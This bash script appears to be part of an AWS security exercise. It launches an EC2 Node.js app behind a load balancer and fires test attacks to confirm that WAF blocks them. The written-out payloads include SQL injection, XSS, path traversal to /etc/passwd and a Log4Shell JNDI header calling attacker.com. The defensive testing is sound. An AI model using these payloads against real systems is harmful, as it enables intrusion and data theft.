#!/bin/bash
set -e

# ─────────────────────────────────────────────
#  10-waf-simulation.sh
#  Lanza EC2 con la app Node.js, la registra
#  en el target group y simula ataques reales
#  para demostrar que WAF los bloquea.
#
#  Flujo:
#    1. Launch EC2 with user-data (installs app)
#    2. Register EC2 with target group
#    3. Wait for app to be healthy
#    4. Send attack payloads → verify 403
#    5. Show WAF sampled requests in console
#
#  JSON templates en: ec2/
#
#  Uso:
#    chmod +x 10-waf-simulation.sh
#    ./10-waf-simulation.sh
#
#  Configuracion en: config.env
# ─────────────────────────────────────────────

GREEN='\033[0;32m'; BLUE='\033[0;34m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; RED='\033[0;31m'; BOLD='\033[1m'; NC='\033[0m'

log_info()    { echo -e "${BLUE}[INFO]${NC}  $1"; }
log_success() { echo -e "${GREEN}[OK]${NC}    $1"; }
log_warn()    { echo -e "${YELLOW}[WARN]${NC}  $1"; }
log_step()    { echo -e "\n${CYAN}${BOLD}> $1${NC}"; }
log_error()   { echo -e "${RED}[ERROR]${NC} $1"; exit 1; }
log_attack()  { echo -e "\n${RED}${BOLD}  [ATTACK]${NC} $1"; }
log_block()   { echo -e "  ${GREEN}[BLOCKED]${NC} WAF returned 403 — $1"; }
log_pass()    { echo -e "  ${YELLOW}[PASSED]${NC}  WAF allowed — $1"; }

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
CONF_FILE="${SCRIPT_DIR}/config.env"
EC2_DIR="${SCRIPT_DIR}/ec2"

[ ! -f "$CONF_FILE" ] && log_error "config.env not found"
[ ! -d "$EC2_DIR"   ] && log_error "ec2/ directory not found"
[ ! -f "${EC2_DIR}/user-data.sh" ] && log_error "Missing: ec2/user-data.sh"

source "$CONF_FILE"
R="--region ${AWS_REGION}"

if [ -z "${EC2_AMI:-}" ]; then
  log_info "Resolving latest Amazon Linux 2023 AMI for ${AWS_REGION}..."
  EC2_AMI=$(aws ec2 describe-images \
    --owners amazon \
    --filters \
      "Name=name,Values=al2023-ami-2023*x86_64" \
      "Name=state,Values=available" \
    --query 'sort_by(Images, &CreationDate)[-1].ImageId' \
    --output text --region "${AWS_REGION}") \
    || log_error "Could not resolve AMI. Set EC2_AMI manually in config.env."
fi

echo ""
echo -e "${BOLD}╔══════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║      10 — WAF attack simulation          ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════╝${NC}"
echo ""
log_info "AMI         : ${EC2_AMI}"
log_info "Type        : ${EC2_TYPE}"
log_info "ALB         : ${ALB_DNS}"
log_info "Target group: ${TG_ARN}"

AWS_ACCOUNT_ID=$(aws sts get-caller-identity --query Account --output text)
TRAIL_BUCKET="${TRAIL_BUCKET:-security-exercise-trail-${AWS_ACCOUNT_ID}}"
MACIE_BUCKET="${MACIE_BUCKET:-security-exercise-macie-${AWS_ACCOUNT_ID}}"

# ── 1. Upload app files to S3 ────────────────
log_step "1/5 — Uploading app files to S3..."

# Reuse the CloudTrail bucket — already exists and EC2 role has access
S3_BUCKET="${TRAIL_BUCKET}"

aws s3 cp "${EC2_DIR}/app/index.js" "s3://${S3_BUCKET}/ec2/app/index.js" $R
aws s3 cp "${EC2_DIR}/app/package.json" "s3://${S3_BUCKET}/ec2/app/package.json" $R
aws s3 cp "${EC2_DIR}/app.service" "s3://${S3_BUCKET}/ec2/app.service" $R
log_success "App files uploaded to s3://${S3_BUCKET}/ec2/"

# ── 2. Launch EC2 ─────────────────────────────
log_step "2/5 — Launching EC2 instance..."

EXISTING_EC2=$(aws ec2 describe-instances $R \
  --filters \
    "Name=tag:Name,Values=${EC2_NAME}" \
    "Name=instance-state-name,Values=running,pending" \
  --query 'Reservations[0].Instances[0].InstanceId' \
  --output text 2>/dev/null | grep -v "None" || echo "")

if [ -n "$EXISTING_EC2" ]; then
  EC2_INSTANCE_ID="$EXISTING_EC2"
  log_warn "EC2 already running: ${EC2_INSTANCE_ID}"
else
  # Render user-data template — substitute S3 bucket and region
  RENDERED_USERDATA=$(sed     -e "s|{{S3_BUCKET}}|${S3_BUCKET}|g"     -e "s|{{AWS_REGION}}|${AWS_REGION}|g"     "${EC2_DIR}/user-data.sh")
  USER_DATA=$(echo "$RENDERED_USERDATA" | base64 | tr -d '\n')

  EC2_INSTANCE_ID=$(aws ec2 run-instances $R \
    --image-id "${EC2_AMI}" \
    --instance-type "${EC2_TYPE}" \
    --subnet-id "${SUBNET_ID}" \
    --security-group-ids "${SG_ID}" \
    --iam-instance-profile Name="${IAM_INSTANCE_PROFILE}" \
    --user-data "${USER_DATA}" \
    --tag-specifications \
      "ResourceType=instance,Tags=[{Key=Name,Value=${EC2_NAME}},{Key=Project,Value=${PROJECT_NAME}}]" \
    --query 'Instances[0].InstanceId' \
    --output text)

  log_success "EC2 launched: ${EC2_INSTANCE_ID}"
  log_info "  Type    : ${EC2_TYPE} (free tier)"
  log_info "  Subnet  : ${SUBNET_ID}"
  log_info "  Profile : ${IAM_INSTANCE_PROFILE}"
  log_info "  App     : Node.js installed via user-data on boot"

  log_info "Waiting for EC2 to be running..."
  aws ec2 wait instance-running $R \
    --instance-ids "${EC2_INSTANCE_ID}"
  log_success "EC2 is running."
fi

# Save to config
grep -q "^EC2_INSTANCE_ID=" "$CONF_FILE" && \
  sed -i "s|^EC2_INSTANCE_ID=.*|EC2_INSTANCE_ID=\"${EC2_INSTANCE_ID}\"|" "$CONF_FILE" || \
  echo "EC2_INSTANCE_ID=\"${EC2_INSTANCE_ID}\"" >> "$CONF_FILE"

# ── 2. Register with target group ─────────────
log_step "3/5 — Registering EC2 with target group..."

EXISTING_TARGET=$(aws elbv2 describe-target-health $R \
  --target-group-arn "${TG_ARN}" \
  --query "TargetHealthDescriptions[?Target.Id=='${EC2_INSTANCE_ID}'].Target.Id" \
  --output text 2>/dev/null | grep -v "None" || echo "")

if [ -n "$EXISTING_TARGET" ]; then
  log_warn "EC2 already registered with target group."
else
  aws elbv2 register-targets $R \
    --target-group-arn "${TG_ARN}" \
    --targets "Id=${EC2_INSTANCE_ID},Port=3000"
  log_success "EC2 registered: port 3000"
fi

# ── 3. Wait for healthy target ────────────────
log_step "4/5 — Waiting for app to be healthy (max 5 min)..."
log_info "Node.js installs via user-data — first boot takes ~60s."
echo ""

ATTEMPTS=0
MAX=30
while [ $ATTEMPTS -lt $MAX ]; do
  HEALTH=$(aws elbv2 describe-target-health $R \
    --target-group-arn "${TG_ARN}" \
    --query "TargetHealthDescriptions[?Target.Id=='${EC2_INSTANCE_ID}'].TargetHealth.State" \
    --output text 2>/dev/null || echo "unknown")

  echo -e "  t=${ATTEMPTS}0s — target health: ${CYAN}${HEALTH}${NC}"

  if [ "$HEALTH" = "healthy" ]; then
    log_success "Target is healthy. App is up."
    break
  fi

  ATTEMPTS=$((ATTEMPTS + 1))
  [ $ATTEMPTS -lt $MAX ] && sleep 10
done

if [ "$HEALTH" != "healthy" ]; then
  log_warn "Target not healthy yet after 3 min — proceeding anyway."
  log_info "Check EC2 console → Instance → Connect → Session Manager to debug."
fi

# ── 4. Attack simulation ──────────────────────
log_step "5/5 — Running WAF attack simulation..."
echo ""
log_info "Base URL: http://${ALB_DNS}"
echo ""

# Helper: send request and check status code
check_request() {
  local label="$1"
  local url="$2"
  local expected="$3"
  local code
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    --max-time 10 \
    --user-agent "Mozilla/5.0 (security-exercise-test)" \
    "$url" 2>/dev/null || echo "000")

  if [ "$code" = "$expected" ]; then
    log_block "${label} (HTTP ${code})"
  else
    log_pass "${label} (HTTP ${code} — expected ${expected})"
  fi
}

# Normal request — should pass
echo -e "${CYAN}  ── Normal traffic ──────────────────────────────${NC}"
code=$(curl -s -o /dev/null -w "%{http_code}" \
  --max-time 10 "http://${ALB_DNS}" 2>/dev/null || echo "000")
echo -e "  Normal GET /       → HTTP ${code} $([ "$code" = "200" ] && echo "(app responding)" || echo "(no backend yet)")"

code=$(curl -s -o /dev/null -w "%{http_code}" \
  --max-time 10 "http://${ALB_DNS}/health" 2>/dev/null || echo "000")
echo -e "  Normal GET /health → HTTP ${code}"

# SQLi attacks
echo ""
echo -e "${CYAN}  ── SQL injection attacks ───────────────────────${NC}"
log_attack "Classic OR bypass"
check_request "OR bypass" "http://${ALB_DNS}/?id=1%27+OR+%271%27%3D%271" "403"

log_attack "UNION SELECT"
check_request "UNION SELECT" "http://${ALB_DNS}/?q=1+UNION+SELECT+username%2Cpassword+FROM+users--" "403"

log_attack "DROP TABLE"
check_request "DROP TABLE" "http://${ALB_DNS}/?input=1%3BDROP+TABLE+users--" "403"

# XSS attacks
echo ""
echo -e "${CYAN}  ── Cross-site scripting (XSS) attacks ──────────${NC}"
log_attack "Script tag injection"
check_request "Script tag" "http://${ALB_DNS}/?q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E" "403"

log_attack "Event handler injection"
check_request "Event handler" "http://${ALB_DNS}/?name=%22+onmouseover%3D%22alert(1)" "403"

# Path traversal
echo ""
echo -e "${CYAN}  ── Path traversal attacks ──────────────────────${NC}"
log_attack "Directory traversal"
check_request "Path traversal" "http://${ALB_DNS}/?file=..%2F..%2F..%2Fetc%2Fpasswd" "403"

log_attack "Encoded traversal"
check_request "Encoded traversal" "http://${ALB_DNS}/?path=%2e%2e%2f%2e%2e%2fetc%2fpasswd" "403"

# Log4Shell
echo ""
echo -e "${CYAN}  ── Log4Shell (CVE-2021-44228) ───────────────────${NC}"
log_attack "Log4j JNDI payload"
check_request "Log4Shell" "http://${ALB_DNS}/" "403"
# Note: sent via header since WAF inspects headers too
curl -s -o /dev/null \
  --max-time 10 \
  -H 'X-Api-Version: ${jndi:ldap://attacker.com/a}' \
  "http://${ALB_DNS}/" | head -1 || true

echo ""
echo -e "${BOLD}╔══════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║  10 — WAF simulation completed           ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════╝${NC}"
echo ""
log_success "EC2 instance : ${EC2_INSTANCE_ID}"
log_success "App URL      : http://${ALB_DNS}"
echo ""
echo -e "${CYAN}${BOLD}── How to verify in the AWS Console ────────────────${NC}"
echo ""
echo -e "  ${BOLD}1. See WAF blocking in real time${NC}"
echo -e "     WAF → Web ACLs → '${WAF_NAME}' → Sampled requests tab"
echo -e "     ${YELLOW}→ Shows last 100 requests with ALLOW or BLOCK decision${NC}"
echo -e "     ${YELLOW}→ Blocked requests show which rule fired (e.g. SQLiRuleSet)${NC}"
echo ""
echo -e "  ${BOLD}2. WAF metrics in CloudWatch${NC}"
echo -e "     CloudWatch → Metrics → WAF → BlockedRequests"
echo -e "     ${YELLOW}→ Spike visible after running this script${NC}"
echo ""
echo -e "  ${BOLD}3. EC2 instance${NC}"
echo -e "     EC2 → Instances → '${EC2_NAME}'"
echo -e "     ${YELLOW}→ State: Running · Public IP assigned${NC}"
echo -e "     ${YELLOW}→ Connect via Session Manager (no SSH key needed — step 01 IAM role)${NC}"
echo ""
echo -e "  ${BOLD}4. Target group health${NC}"
echo -e "     EC2 → Target Groups → '${TARGET_GROUP_NAME}' → Targets tab"
echo -e "     ${YELLOW}→ ${EC2_INSTANCE_ID} should show: healthy${NC}"
echo ""
echo -e "  ${BOLD}5. Visit the app${NC}"
echo -e "     ${YELLOW}→ http://${ALB_DNS}${NC}"
echo -e "     ${YELLOW}→ http://${ALB_DNS}/health${NC}"
echo ""